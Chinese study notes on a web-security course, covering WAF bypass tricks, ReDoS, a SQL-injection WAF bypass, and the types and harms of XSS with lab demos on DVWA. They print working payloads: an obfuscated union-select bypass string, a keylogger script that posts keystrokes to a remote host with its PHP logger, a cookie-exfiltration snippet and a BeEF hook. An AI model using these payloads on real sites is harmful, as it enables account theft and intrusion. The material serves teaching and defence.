**原理**：当前 HTTP 服务依据 **RFC2616 标准**，通常有以下 **8 种方法**：`OPTIONS`、`GET`、`HEAD`、`POST`、`PUT`、`DELETE`、`TRACE`、`CONNECT`。当向 Web 服务器发送**畸形请求（非标准 HTTP 数据包）**时，Web 服务器出于**兼容性考虑会尽力解析**这些畸形包，而 WAF 处理这种畸形包时**可能不拦截**。

> [!tip] 关联记忆
> 原文点明："其实，在 HTTP 管道化的绕过中，我们也用到了它来绕过。" —— 畸形包往往是**其他绕过方式的底层构件**（如管道化里的畸形请求行）。

##### ⑧ HTTP 管道化（p248-p249）

**原理**：HTTP 管道化允许**多个 HTTP 请求通过一个套接字同时被输出**，而不用等待相应的响应；请求者会等待各自的响应，这些响应按之前的请求顺序依次到达。因为多个请求可被同时传送，**如果 WAF 只检测第一个请求而忽略了后面的请求，就可以被绕过**。

**利用步骤（原文顺序）**：
1. 先把 HTTP 协议的 `Connection` 字段设置为 **`keep-alive`**；
2. 之后把 `Content-Length` 设置为想要的值，**来隐藏后面的威胁信息**。

**具体构造**：原 HTTP 数据包为 `a=1`，将 `Content-Length` 设置为 `3`，然后用畸形包 `a=1GET XXX HTTP/1.1`（到此不换行），再换行跟上 `Host` 和 `Connection` 等信息，使得 `GET XXX HTTP/1.1` 达到绕过 WAF 检查的效果。

##### ⑨ HTTP 组合绕过（p249）

**核心思想（一句话必背）**：运用 **WAF 和服务端的协议解析差异**，使得**服务端能够解析我们的消息，而 WAF 无法解析所以跳过检测**。

**效果**：9 种方式可灵活组合，成功绕过的概率也会提高。

> [!question] 思考题（原文）
> "在这一节课，我们学习了很多 WAF 绕过方式，但是 WAF 绕过与反绕过一直是在对抗升级的，只学习这些技巧还远远不够，那么从攻击者视角来看，**WAF 绕过的本质是什么呢？利用的本质问题又是什么呢？**"
> → 原文给出了三条可参考答案：① 本质就是本节标题——**失效的输入检测**；② 本质是**攻击者与防御者之间的信息不对称**（留言 E-N 观点）；③ 本质就是"解析差异"（本讲正文结论）。

#### 案例一：ReDoS —— 正则表达式算法触发的失效输入检测（p249-p251）

**原理**：正则表达式本身会进行较复杂的判断，若触发极端情况就会让程序运行变得很慢。攻击者故意让程序使用正则表达式触发这种极端情况，使程序**等待很久** → 拒绝服务攻击（ReDoS）。

**极端情况的来源（NFA + 回溯）**：
- 有问题的正则算法构建了一个**非确定性的有限自动状态机（NFA）**，对于每对状态和输入符号，可能都有**多个下一个状态**；
- 引擎开始进行转换直到输入结束，由于存在多种可能的下一个状态，算法会**一一尝试所有可能的路径**，直到找到匹配项或全部失败；
- 这种"输入不匹配时返回到之前位置、重新采取不同路径，直到探索完所有可能路径"的机制，叫做**回溯**。

**量化示例（必背数字）**：

| 输入 | 可能路径数 | 说明 |
| --- | --- | --- |
| `aaaaX` | **16** 条 | 例如 `1->2->3->3->3` 只是其中之一；匹配结果为 `aaaaa` 与 `aaaaX` 不一致 → 失败 → 继续下一条 → 最终需遍历全部 16 条 |
| `aaaaaaaaaaaaaaaaX`（16 个 a） | **65536** 条 | 路径数爆炸式增长 |

**漏洞代码（原文原样）**：

```php
if (preg_match("/(a+)+b$/",$pass)) {
             /* store first result set */
         echo "match success";
     }
     else {
         echo "match failure";
}
```

**靶场触发输入（原文原样）**：

```text
aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaabbaaaaaaaaaaaaaaaaaaaaaaaaaa
```

**检测/利用步骤**：
1. 靶场位置：谜团上的"极客时间 - 漏洞挖掘与智能攻防实战" → 题目 **ReDoS** → 运行靶机；
2. 输入上述长串 → 系统出现**卡顿**，一段时间后出现"**匹配失败，回溯次数已用尽**"的提示；
3. 原因：PHP **内置了正则匹配的回溯上限次数**，当回溯次数超出该限制时就返回匹配失败。

> [!tip] 一个重要的防御洞察
> 这个 PHP 内置上限是**在输入检测失效的情况下，减轻 ReDoS 对 PHP 应用影响**的兜底机制。也就是说：语言运行时层面的"回溯上限"本身就是一道防线，但它只是**缓解**，根因仍是 `(a+)+` 这类**嵌套量词**导致的指数级回溯。

**修复方案**：
1. 避免嵌套量词（`(a+)+`、`(a*)*`、`(a|a)*` 等），改写为无歧义的等价正则；
2. 使用**线性时间**的正则引擎（如 RE2）或对不可信输入禁用回溯型引擎；
3. 对用户可控的正则输入设置**长度上限**与**超时**；
4. 原文观点："在我看来，这是因为正则表达式算法不成熟导致的……不幸的是出于某些原因，大多数正则表达式都会使用更简单的算法。"

> [!info] 建议复习原书图表：第 249 页 - 图「正则表达式 `^(a+)+$` 的 NFA」
> 核心结论：NFA 中"多个可能的下一状态"是回溯的根源；嵌套量词让路径数随输入长度**指数增长**，这是 ReDoS 的能量来源。

#### 案例二：安全狗 V4.0 绕 WAF 实例（p251-p252）

**靶场**：安全狗 V4.0 网页（APACHE）版，访问 `inject.php`。

**后端代码（原文原样）**：

```php
<?php
$id = $_GET['id'];
$con = mysql_connect(“localhost”,”root”,”root”);
if (!$con){die(‘Could not connect: ‘ . mysql_error());}
mysql_select_db(“dvwa”, $con);
$query = “SELECT first_name,last_name FROM users WHERE user_id = ‘$id’; “;
$result = mysql_query($query)or die(‘<pre>’.mysql_error().’</pre>’);
while($row = mysql_fetch_array($result))
{
echo $row[‘0’] . “&nbsp” . $row[‘1’];
echo “<br />”;
}
echo “<br/>”;
echo $query;
mysql_close($con);
?>
```

**步骤 1：原始 payload 被拦截**

```text
?id=1' and 1=2 union select database(),2 --+
```

**步骤 2：改造后绕过**

```text
?id=1'//*!14400and*//1=2//*//*//union//*!88888cas*//*/%0a*a*//select//**//*//*/
```

**绕过原理**：`/*! … */` 是 **MySQL 为保持兼容性**而设计的语法——把一些**特有的、仅在 MySQL 上使用的语句**放在 `/*!…*/` 中，使得这些语句在其他数据库中不会被执行，但**在 MySQL 中会被执行**。利用这个组合即可绕过 WAF，成功获取当前数据库名称。

> [!note] 载荷拆解（复习用）
> - `/*!14400and*/`：`14400` 是 MySQL 版本号标记，表示"版本 ≥ 5.5.0 时才执行其中的 `and`"；
> - `/*!88888cas*/`：同理，用远超当前版本号的数字让部分解析器忽略、MySQL 侧按版本规则处理；
> - `%0a`：换行符，用于打断 WAF 的关键字连续匹配；
> - 满屏的 `/` 与 `*` 组合是典型的**注释混淆**，用于破坏 WAF 的 token 切分。

#### 安全实践：WAF 厂商如何防范自己的 WAF 被绕过？（p252-p253）

**问题背景**：请求的 payload 经过**混淆或编码**想要绕过 WAF；如果在 HTTP 请求中添加编码，很可能绕过 WAF 规则，导致**本应被拦截的请求还是得到了响应数据**。

**行业做法**：通常云 WAF 厂商都会**自研解码引擎**；针对不同使用场景（互联网、金融、政企）提供**不同的解码组合方案**。

**案例：华为云 WAF** —— 可以做到将 **11 种编码还原**，使得通过这些编码/混淆绕过 WAF 的方法变得无效。

**案例：nginx + lua 的 URI 编解码（原文原样）**：

```lua
#uri转码
local function _uri_decode(value)
   local value = tostring(value)
   return ngx.unescape_uri(value)
end 
local function _uri_encode(value)
   local value = tostring(value)
   return ngx.escape_uri(value)
end
```

> [!note] 为什么这能防绕过
> 在接收到 payload 后**先进行 URI 解码**，可以帮助 WAF 系统判断出"借助 URI 编码尝试绕过"的攻击行为，从而使 WAF 的防御效果更好。本质上是把"WAF 看到的报文"尽量对齐"服务端最终看到的报文"，**消除解析差异**——这正是第 9 种绕过方式的反向解法。

#### 应对失效输入检测的 4 种检测方式（p253-p255）

| 方式 | 要点 | 擅长领域 |
| --- | --- | --- |
| **静态分析** | 自动静态分析可检测一些不正确的输入验证；有的工具允许用户**指定应用类型**并运行特定检测方法；有的内置知名验证框架信息（如 **Struts**），若判断输入验证调用了已知框架，就**降低该框架有效验证的探测优先级**，让设计者专注于**输入验证的盲点** | 快速覆盖、按框架降噪 |
| **模糊测试** | 向软件提供**意外的输入**，软件可能"崩溃"、不稳定，并可能生成应用程序控制的错误消息；出现异常或解释器生成错误信息，即表明**对输入的检查和处理未达内在逻辑需求** | 发现运行期异常，能发现源码分析遗漏的问题 |
| **源代码分析** | 可用**源代码弱点分析器**自动分析，也可以手动分析 | 白盒覆盖，能发现模糊测试覆盖不到的路径 |
| **架构及设计审查** | 按标准检查系统（**IEEE 1028 标准**，可应用于需求、设计、源代码等）、**形式化方法 / 正确构造**、**攻击建模** | 从设计源头消除问题 |

> [!warning] 高频结论：4 种方式必须组合使用
> 原文明确："即使经过源代码分析，模糊测试依然能够发现新的问题；而单纯通过模糊测试，也很有可能无法覆盖到源代码分析这种白盒测试的结果。因此，这 **4 种方式组合使用的效果更好**。"

#### 总结与思考题（p255-p256）

- 第 19、20 讲共覆盖 **6 种失效的输入检测**，其中 WAF 及绕过最复杂；
- 绕过的**核心思想**只有一条：运用 WAF 和服务端的**协议解析差异**，使服务端解析了消息而 WAF 无法解析从而跳过检测。

> [!info] 建议复习原书图表：第 255 页 - 图「失效的输入检测脑图」
> 核心结论：6 种失效输入检测（不安全输入检查 / 中间件输入输出 / 不安全映射 / 编码及转义 / 编码及混淆 / WAF 及绕过）构成一张完整脑图，建议与第 19 讲的 5 种合并记忆。

> [!question] 精选留言摘录（p256-p257）
> - **webmin**（2022-02-13）：对思考题"WAF 绕过的本质是什么、利用的本质问题是什么"想了几天没有可接受的答案，希望老师后续揭晓。（原文未给出作者正面回答）
> - **peter**（2022-02-11）四问：① 常见 WAF 有哪些？win10 自带防火墙是 WAF 吗？② HTTP 管道化怎么设置？③ 攻击前不知道对方用什么 WAF 怎么办，是逐个试吗？④ 输入检测的四种方法是事前做的吗（上线前措施）？——**原文未附作者答复**。
> - **E-N**（2022-02-09）：窃以为 WAF 绕过的本质就是本节标题**失效的输入检测**，利用的本质问题是**攻击者与防御者之间的信息不对称**。

## 第四篇 前端攻防与内容注入（讲 21-24，p258-p300）

> [!abstract] 本篇主线
> 攻击面从"后端"转向"前端与数据格式"：**XSS**（上中下三讲：是什么 → 有什么危害 → 怎么检测与防御）+ 资源注入（XXE）。共同底层逻辑仍是**注入**——把不可信数据当成代码去解释执行，只不过解释器从 SQL/命令行换成了**浏览器 JS 引擎**与 **XML 解析器**。

### 21｜XSS（上）：前端攻防的主战场（p258）

> [!abstract] 本讲主线
> XSS 是**针对前端的注入攻击**（前两讲的 SQL 注入、命令注入针对后端）。本讲回答三件事：XSS 是什么（定义与命名由来）、三类 XSS 各自如何产生（反射型 / 存储型 / DOM 型）、以及每类的靶场实证。

#### 什么是 XSS（p258-p259）

| 维度 | 内容 |
| --- | --- |
| 全称 | **Cross-site scripting**（跨站脚本攻击） |
| 缩写由来 | 之所以缩写为 **XSS** 而不是 CSS，是因为 **CSS 这个简称已经被占用了**（被层叠样式表占用） |
| 地位 | **OWASP TOP10 之一** |
| 攻击原理 | **浏览器将用户输入的恶意内容当做脚本去执行**，从而导致恶意功能执行；这种针对**用户浏览器**的攻击即跨站脚本攻击 |
| 前端/后端定位 | 前端主要负责数据渲染、把信息更好地展示给用户；后端负责获取数据。XSS 属于**针对前端**的攻击 |

**三种类型总览（原文分法）**：反射型 XSS、存储型 XSS、DOM 型 XSS。

> [!info] 建议复习原书图表：第 259 页 - 图「XSS 攻击的三种类型」
> 核心结论：三者的分水岭在于"**恶意数据是否落库**"以及"**是否经过后端**"——反射型不落库且经后端，存储型落库且经后端，DOM 型两者皆无。

#### 反射型 XSS（p259-p263）

**原理**：当应用程序将收到的用户输入，**直接作为 HTML 输出的一部分**，并且**未经验证或转义**，攻击者就可以输入 JavaScript 脚本，使受害者的浏览器执行任意 JavaScript 代码。

**命名由来**：之所以称之为"反射型"，是因为这种攻击**需要用户提供一个恶意输入，然后页面据此进行反射，执行攻击的命令**。

**靶场实证（DVWA，GET 型）**：
- 靶场要求输入并上传两个参数 `First name` 与 `Last name`；
- Web 应用接收参数后显示在页面上，如 `Welcome firstname lastname`；
- 查看页面元素，可见输入的参数**直接被放在 HTML 的 body 中**：

```html
<body>
 # ...
 <div id="main">
 # ...
 "Welcome first name last name"
 </div>
```

**载荷 1（无限制，直接生效）**：

```html
<script>alert(1)</script>
```

即在 `First name` 中输入上述内容，`Last name` 中随意输入（例如 `abc`）→ 恶意脚本 `alert(1)` 执行成功，弹出警告框。注入后页面源码变为：

```html
<body>
 # ...
 <div id="main">
 # ...
 " Welcome “
 <script>alert(1)</script>
 ” abc "
 </div>
```

**从"攻击自己"到"攻击别人"**：`First name` 与 `Last name` 都是 **GET 方式上传的参数**，GET 参数会出现在链接中，因此对应的**恶意链接**形如：

```text
http://1e2b92939584409b89297897efdf1599.app.mituan.zone/xss_get.php?firstname=%3Cscript%3Ealert(1)%3C/script%3E&lastname=abc
```

> [!note] 原文链接被截断
> 原文中该 URL 只显示到 `?firstname=%` 便被 PDF 换行截断，后文描述为"将 First name 设为 `<script>alert(1)</script>`、Last name 设为 `abc`"。上面的完整链接是**按原文语义补全的 URL 编码形式**（`<`→`%3C`、`>`→`%3E`），非原文逐字内容，特此标注。

**传播步骤**：把恶意链接**发送给目标** → 受害者点击链接 → 恶意命令在受害者浏览器执行。

**受到限制时如何破解（标签闭合）**：
- 场景：输入 JavaScript 脚本但**不执行**；查看页面源码发现输入被 `<p></p>` 包裹（HTML 中代表其中内容为**文本**）：

```html
<p>Hello <script>alert(1)</script>, please vote for your favorite movie.</p>
```

- 绕过思路：**类似 SQL 注入中的闭合操作** —— 把 `<p>` 标签闭合：

```text
# 输入为：
</p><script>alert(1)</script><p>
# 响应的 html 变为：
<p>Hello </p><script>alert(1)</script><p>, please vote for your favorite movie.
```

**反射型 XSS 的两个特点（必背）**：
1. **非持久化**：用户必须点击带有恶意参数的链接才能引起攻击；
2. **影响范围小**：只有点击了恶意链接的用户才会受到攻击。

#### 存储型 XSS（p263-p264）

**原理**：应用程序通过 Web 请求获取**不可信赖的数据**，在**未检验数据是否存在 XSS 代码**的情况下便将其**存入数据库**；当下一次从数据库中获取该数据时，程序也**没有对其进行过滤**，使得页面再次执行 XSS 代码。与反射型不同，存储型 XSS **可以持续攻击用户**。

**攻击三步（必背流程）**：

| 步骤 | 内容 | 关键点 |
| --- | --- | --- |
| 第一步：**上传** | 攻击者把恶意代码上传 | 常见位置：**留言板、评论区、用户头像、个性签名、博客**；Web 应用**没有限制上传内容**且**存到了数据库** → 第一步成功 |
| 第二步：**读取** | 让 Web 应用去读取之前存储的恶意代码 | 例如访问留言板时系统自动读取并显示所有数据；若恶意代码**未被限制** → 第二步成功 |
| 第三步：**解析执行** | 系统解析内容时没有成功限制恶意代码 | 存储的恶意命令被执行 → 攻击成功 |

**靶场实证（博客）**：在博客中输入 `<script>alert(1)</script>` 并点击上传 → 页面刷新并弹出警告框 `1` → **之后这个页面每次被访问都会引起恶意命令执行**。这说明恶意输入被上传到数据库，且 Web 应用读取并解析了它。

**危害性对比**：存储型 XSS 的危害性**远远高于**反射型 XSS，因为它会影响到**所有访问到受攻击 Web 页面的用户**。

#### DOM 型 XSS（p264-p266）

**先说 DOM**：DOM 即**文档对象模型**，它可以将文档解析成一个由**节点和对象**（包含属性和方法的对象）组成的结构集合；简单来讲，它**将 Web 页面和脚本程序连接起来**。

**定义**：DOM 型 XSS 其实是一种**特殊类型的反射型 XSS**，通过 **JavaScript 操作 DOM 树动态地输出数据到页面**，而**不依赖于将数据提交给服务器端**，是基于 DOM 文档对象模型的一种漏洞。

**与反射型的关键差异（必背对比表）**：

| 对比项 | 反射型 XSS | DOM 型 XSS |
| --- | --- | --- |
| 是否经过后端 | **经过后端语言处理**后，页面引用后端输出生效 | **不经过后端**，由 JavaScript 对 DOM 树直接操作后插入页面 |
| 能否被 WAF 拦 | 可能被拦（WAF 基于后端/请求侧拦截） | **可以绕过 WAF 检测**（WAF 是基于后端进行拦截的） |
| 危害性 | 较小（需诱导点击、不持久） | **更大** |
| 触发函数示例 | 服务端 echo/print 类输出 | `document.write`、`innerHTML`、`eval`、`location.hash` 等 |

> [!tip] 实战价值（原文表述）
> "当我们遇到要绕 Waf 的时候，就可以使用这种攻击，因为 Waf 是基于后端进行拦截的。" —— 这是 DOM 型 XSS 在攻防中的独特定位。

**靶场实证（DVWA XSS(DOM)）**：
1. 登录后选择 **DVWA Security 为 low**，打开 XSS(DOM) 靶场；
2. 页面只有一个选择框，无法直接输入；点击 Select 按钮后发现是**通过 GET 方式上传的参数**，这给了我们输入机会；
3. 查看页面源代码：

```javascript
if (document.location.href.indexOf(“default=“) >= 0) {
                       var lang = document.location.href.substring(document.lo
                       document.write(“<option value=‘” + lang + “’>” + decode
                       document.write(“<option value=‘’ disabled=‘disabled’>——
                   }
```

4. 分析结论：该页面**没有经过后端处理**，是直接用 **`document.write` 函数**将输入显示在页面中，**并且没有做任何限制**；`decodeURI` 会对参数解码后拼接进 `document.write` 的字符串 → 典型 DOM 型 XSS。
5. 恶意链接：

```text
http://51277f5dd0db4fd0a6272f5f647b27b8.app.mituan.zone/vulnerabilities/xss_d/?default=<script>alert(1)</script>
```

→ 攻击成功，弹出警告框。

> [!warning] 原文代码/链接不完整
> ① 上面 JS 源码三行均被 PDF 换行截断（`substring(document.lo…`、`decode…`、`——…`），**非完整代码**；② 恶意链接原文只给出到 `?` 为止，**载荷部分缺失**。此处按 DVWA XSS(DOM) 的标准做法与原文语义补全（`default=<script>alert(1)</script>`），仅作理解用，标注为补全内容。

#### 总结（p267）

- XSS 主要分为**反射型、存储型、DOM 型**三类；
- 反射型：需要用户提供恶意输入，页面据此反射执行；输入被 HTML 标签限制时可用**闭合**解除限制；**非持久化、影响范围小**；
- 存储型：未检验就入库、再读出时未过滤，可**持续攻击**所有访问者；
- DOM 型：特殊反射型，**不经过后端**，由 JS 操作 DOM 树插入页面，**可绕过 WAF**，危害更大。

> [!question] 思考题（原文）
> "XSS 攻击有什么防范方法吗？"
> → 精选留言 **DoHer4S**（2022-02-11）给出 4 条高质量答案，可直接作为答题模板：
> 1. **严格的输入检测以及对恶意字符的过滤**：在接收用户端输入时进行验证和限制，对非法字符进行过滤；
> 2. **对后端传输到前端的输出进行编码**，防止其被解析成为动态内容；
> 3. 使用 HTTP **`Content-Type` / `X-Content-Type-Options`** 字段对非引用 HTML 和 JavaScript 的 HTTP 响应进行限制；
> 4. 使用 HTTP 协议中的 **`Content-Security-Policy`** 来限制引用外部的 JavaScript 资源。
>
> 另一条留言 **peter**（2022-02-12）追问："DOM 型 XSS 攻击，只是修改页面，能造成什么危害吗？" —— 原文未附作者答复（答案见第 22 讲：任意 JS 执行 = 任意前端能力）。

### 22｜XSS（中）：跨站脚本攻击的危害性（p269）

> [!abstract] 本讲主线
> 上一讲只是让页面弹出一个警告框，"看上去没什么作用"，但本讲要证明：**XSS 本质上就是一个"任意 JavaScript 命令执行漏洞"**。只要更换不同的 JavaScript 语句，就能实现各种攻击行为。四类危害：盗取 cookie、按键记录和钓鱼、广告植入、欺骗跳转；最后引入自动化利用框架 **BeEF**。

#### XSS 攻击的危害全景（p269）

| # | 危害类型 | 依赖的 XSS 类型 | 核心 JS 能力 |
| --- | --- | --- | --- |
| 1 | **盗取 cookie** | 反射型 / DOM 型 / 存储型均可 | `document.cookie` + 外带请求 |
| 2 | **按键记录和钓鱼** | DOM 型（DVWA 靶场） | `document.onkeypress` / `XMLHttpRequest` / 伪造登录框 |
| 3 | **广告植入** | **存储型**（让所有访问者都看到） | `document.writeln` + `<iframe>` |
| 4 | **欺骗跳转** | 存储型 | `window.location.href` |

> [!info] 建议复习原书图表：第 269 页 - 图「XSS 攻击的四种危害」
> 核心结论：四种危害并非四种漏洞，而是**同一个 JS 执行能力的四种用法**；"页面中一切 JavaScript 代码可以实现的功能，我们都能实现"。

#### 危害一：盗取 cookie（p270-p272）

**先明确 cookie 是什么**：在 HTTP 请求中，cookie 代表**登录信息**。在 Web 应用登录成功后，**服务器端会生成一个 cookie** 并把它发送给我们，供之后访问时使用。

> [!warning] 为什么拿到 cookie 就危险
> 原文："如果攻击者拿到 cookie 信息了，那他就可以实现**登录我们的账号**，这是非常危险的，所以我们平时需要保护好我们的 cookie 信息。"
> → 注意精选留言中 **peter**（2022-02-15）对这句话的质疑：既然拿到 cookie 就能直接访问、相当于绕过了登录，为什么文中还说"可以登录我们的账号"，听起来好像还需要用户名+密码？**原文未附作者答复**。此处理解为：拿到会话 cookie 后即可**直接以受害者身份访问**，无需再走登录流程；原文表述不够严谨，复习时按"会话劫持"理解。

**payload 演进（从弹窗到外带）**：

```html
# 上一讲的 payload：只是弹窗
<script>alert(1)</script>
```

```html
# 本讲的 payload：创建 Element 对象，把 src 指向监听地址，用 GET 方式上传 document.cookie
<script>var pic=document.createElement("img");pic.src="http://127.0.0.1:2222/ge
```

**原理拆解**：
1. 调用 JavaScript 创建一个 **Element 对象**（这里是 `img`）；
2. 将这个对象的 **`src` 设置为我们监听的地址端口**；
3. 向这个地址用 **GET 方式上传参数 `document.cookie`**；
4. 攻击者监听端收到 GET 请求 → **cookie 值被接收** → 窃取成功。

> [!warning] 原文载荷截断
> 上述第二条 payload 在原文中被 PDF 换行截断于 `.../ge`，完整语义应为 `pic.src="http://127.0.0.1:2222/getcookie.php?c="+document.cookie;document.body.appendChild(pic);` 之类。**原文未提供完整代码，此处不做补全，仅标注缺失**。

**修复方案（防御视角）**：
- 为会话 Cookie 设置 **`HttpOnly`**（使 `document.cookie` 读不到）、**`Secure`**、**`SameSite`**；
- 会话绑定 IP/UA、设置合理过期时间、关键操作二次认证；
- 根因仍是**消除 XSS 注入点**（见第 23 讲）。

#### 危害二：按键记录和钓鱼（p272-p274）

**按键记录 payload（原样）**：

```html
<script src=http://192.168.3.193/keylogger.js></script>
```

**`keylogger.js` 内容（原样）**：

```javascript
document.onkeypress = function(evt) {
   evt = evt || window.event;
   key = String.fromCharCode(evt.charCode);
   if(key) {
       var http = new XMLHttpRequest();
       var param = encodeURI(key);
       http.open("POST","http://192.168.3.193/keylogger.php",true);
       http.setRequestHeader("Content-type","application/x-www-form-urlencoded
       http.send("key="+param);
   }
}
```

**`keylogger.php` 内容（原样）**：

```php
<?php
 $key=$_POST['key'];
 $logfile="keylog.txt";
 $fp = fopen($logfile,"a");
 fwrite($fp,$key);
 fclose($fp);
?>
```

**检测/利用步骤**：
1. 仍选 DVWA 的 XSS(DOM) 靶场，仅更换 payload 为上述 `<script src=...>`；
2. 这段代码**调用远程地址中的 JavaScript 文件**，使得 `keylogger.js` 中的代码被执行；
3. `keylogger.js` 创建一个**监听按键的事件**，记录用户在当前页面按下的**每一个键**，并**通过 POST 方式上传**到攻击者用来存储按键记录的服务器；
4. `keylogger.php` 将接收到的 `key` **追加写入 `keylog.txt`**；
5. 在被攻击页面随意按键 → 记录服务器已获取到按键内容并存入 `keylog.txt`。

> [!warning] 原文截断
> `http.setRequestHeader("Content-type","application/x-www-form-urlencoded` 一行**缺少右括号与右引号**，为 PDF 提取/排版截断，按原文保留；实际应为 `...,"application/x-www-form-urlencoded")`。

**升级为钓鱼攻击**：对上述按键记录做加工，用 JavaScript **创建出一个伪造的登录框**，用户很可能上当并在其中输入用户名和密码，攻击者利用按键记录即可获取这些信息。

> [!note] 为什么叫"钓鱼"（原文比喻，形象必记）
> "在钓鱼中我们就会利用鱼饵，将锋利的鱼钩伪装成美味的食物，这样就能骗得鱼儿上钩。" —— XSS 伪造的登录框 = 美味的食物，按键记录 = 鱼钩。

#### 危害三：广告植入（p274-p276）

**必须用存储型 XSS**：这样才能使**所有访问受攻击页面的用户都会看到广告**。靶场选用 DVWA 存储型 XSS（需输入 Name 和 Message）。

**payload（原样，原文同样被截断）**：

```html
<script>document.writeln("<iframe scrolling='no' frameborder='0' marginheight='
```

**原理**：这段恶意负载可以在当前页面**以行的方式输出 src 对应的内容**，把广告的地址设置为 `src` 即可 → 广告弹出。

**绕过 DVWA 输入长度限制的两种方法（必背）**：

| 方法 | 步骤 | 特点 |
| --- | --- | --- |
| **方法一：BurpSuite 拦包改包** | 先随意输入**符合长度要求**的 Message 内容 → 用 BurpSuite **拦截并修改**，将 Message 内容改为想要的恶意负载 | 不改前端，改**传输中的报文** |
| **方法二：改前端限制** | 在 Message 输入框内**右键 → 检查**，代码高亮显示 → 找到"**最多输入 50 个字符**"的限制 → 把 50 改为 **1000 或更大** | 在**前端**进行修改，改完即可任意输入 |

> [!tip] 防御启示
> 这两种方法都说明一件事：**前端的长度/格式校验只是体验优化，不是安全控制**。任何 `maxlength`、正则、JS 校验都可以在浏览器里被绕过，服务端必须独立校验。

#### 危害四：欺骗跳转（p276-p277）

**payload（原样）**：

```html
<script>window.location.href=“跳转的目的地址”;</script>
```

**原理**：这段负载也是 JavaScript 代码，它可以使得**当前页面跳转到设置的目的地址**。

**触发条件**：需要**存储型 XSS**（本例仍为 DVWA 存储型 XSS），并且**同样需要绕过输入长度限制**。

**危害说明**：当访问被攻击页面时，页面会**自动跳转到攻击者设置的地址**；若攻击者把这个地址**伪造为被攻击的页面**，很容易迷惑访问用户，使其误以为这就是被攻击的页面，事实上用户已落入攻击者圈套。

#### BeEF 的使用（p276-p279）

**定位**：BeEF 是 **XSS 攻击自动利用神器**。利用它不需要手动设计负载，就可以进行各种各样的攻击操作。

**安装与启动（原样命令）**：

```bash
# 在 kali 虚拟机中安装
sudo apt install beef-xss
# 如果失败，先更新 apt 再重新安装
sudo apt-get update

# 启动
sudo beef-xss
```

启动后它会**自动弹出一个 Web 页面**，这就是该软件的用户界面。

**利用步骤**：
1. 先完成一次 XSS 攻击（本例用 DVWA 存储型 XSS），在 Message 框内输入恶意负载；
2. 假设 BeEF 工具所在服务器地址为 `192.168.3.101`，负载设置为：

```html
<script src="http://192.168.3.101:3000/hook.js"></script>
```

3. 每当这个页面被访问，都会触发注入的 JavaScript 代码，使页面向恶意服务器请求 **`hook.js`** 文件。可以简单认为 **`hook.js` 是 BeEF 的一个接口**，之后在 BeEF 调用的命令都通过这个接口实现；
4. 在 BeEF 页面的 **Hooked Browsers** 一栏可以看到被攻击目标；
5. 示例中的两个 IP：`192.168.3.124` 是**被攻击服务器（DVWA 靶场）IP**，`192.168.3.102` 是**访问被攻击服务器的用户机器 IP**；点击 **Current Browser** 即可发起攻击行为；
6. 选中 **Commands** 一栏，根据描述选择想要的攻击行为，例如 **GET Cookie** → 直接获取到 cookie 信息，"这比我们手动去获取 cookie 简单很多"；
7. 另一个功能：**Deface Content**（改变页面内容）—— 在其中设置内容后点击执行，DVWA 靶场页面即变为刚设计的内容。

> [!note] 规模（原文）
> "其实 BeEF 的非常强大，它具有**几百个不同的攻击命令**，你可以一一尝试去把玩它们。"

> [!warning] 合规边界提醒（本笔记立场）
> 上述 BeEF 内容按原书结构整理，仅用于理解 **XSS 危害的原理与盲区**，从而反推防御（HttpOnly、CSP、输入过滤、输出编码）。**请勿对任何未授权目标实施。**

#### 总结与思考题（p280）

- 手动利用四类危害：盗取 cookie、按键记录和钓鱼、广告植入、欺骗跳转；
- 本质结论：**这就是一个任意 JavaScript 命令执行漏洞**，只要更换不同的 JavaScript 语句就能实现这些攻击；**实现 XSS 攻击的能力，和 JavaScript 的掌握程度息息相关**；
- BeEF 让攻击者不必亲自构造 JavaScript 代码，直接使用设计好的代码发起攻击。

> [!question] 思考题（原文）
> "除了这节课中提到的 XSS 攻击种类，你还能想到别的攻击种类吗？"
> → 精选留言 **DoHer4S**（2022-02-14）：XSS 攻击还可以**盗取 CSRF TOKEN 来进行 **CSRF** 攻击**（这是标准答案级别的补充：XSS 可以击穿 CSRF Token 这一防御措施）。
> → 精选留言 **peter**（2022-02-15）追问三点：① 拿到 cookie 后是否等于绕过登录；② BeEF 的 Hooked Browsers 界面上 `192.168.3.102` 前面几个"?"是什么意思（乱码？还是其他含义？）；③ 本专栏所用的软件、脚本是否放在公共地方。**原文均未附作者答复**。

### 23｜XSS（下）：检测与防御方案解析（p282）

> [!abstract] 本讲主线
> 从防御方视角闭环：① **检测**——用 XSStrike 自动判断页面是否存在 XSS；② **防御**——输入过滤（黑名单/白名单）+ 输出编码 + 安全标签选择；③ **缓解**——CSP 作为最后一道防线；④ **拓展**——JavaScript 混淆技术（说明"防范 XSS 防不胜防"）。

#### XSS 攻击的检测：XSStrike（p283-p285）

**工具定位**：XSStrike 是一款 XSS 检测工具，它的**大多数 payload 都由作者精心构造**，具有**极低的误报率**；它会根据输入**智能地生成合适的 payload** 进行探测。它是 **Python 脚本**，兼容性很好。

**重要配置项（原样）**：

```text
-h                #提示信息
-u                 #目标地址
-data             #通过post方式上传数据
--headers          #配置请求头信息，包括cookie等
```

| 参数 | 含义 |
| --- | --- |
| `-h` | 输出提示信息；不知道如何使用时用它能快速获取用法 |
| `-u` | 设置**被测试目标的链接**，是检测时**必须**的一个参数 |
| `-data` | 需要用 **POST** 方式上传参数时使用 |
| `--headers` | 配置请求头信息，其中包括熟悉的 **cookie** 信息配置 |

**实战命令（原样，原文 URL 被截断）**：

```bash
sudo python3 xsstrike.py -u 'http://b6b7183d85ac4d36bb9449cb938ef977.app.mituan
```

**工作流程（与 sqlmap 对照记忆）**：

| 步骤 | XSStrike 行为 | 类比 sqlmap |
| --- | --- | --- |
| 1 | 首先**判断是否有 WAF 存在** | `checkWaf` |
| 2 | 对参数进行测试，获取页面响应 | `heuristicCheckSqlInjection` |
| 3 | **据此生成 payload** | `boundaries.xml` + `payloads` 组合 |
| 4 | 将 payload 按 **Confidence** 从大到小排序 | 优先级排序 |
| 5 | 按顺序逐一检测，根据注入 payload 与响应内容生成 **Efficiency** 评分 | 页面相似度 / 响应比对 |
| 6 | **评分高于 90** → 标记为成功并输出到命令行；否则认为无效 | 判定阈值 |

**两个评分概念（必背）**：

| 概念 | 定义 | 取值范围 / 阈值 |
| --- | --- | --- |
| **Confidence** | 代表 XSStrike 开发人员对于这个 payload **成功的信心** | **0-10**，值越高注入成功可能性越大 |
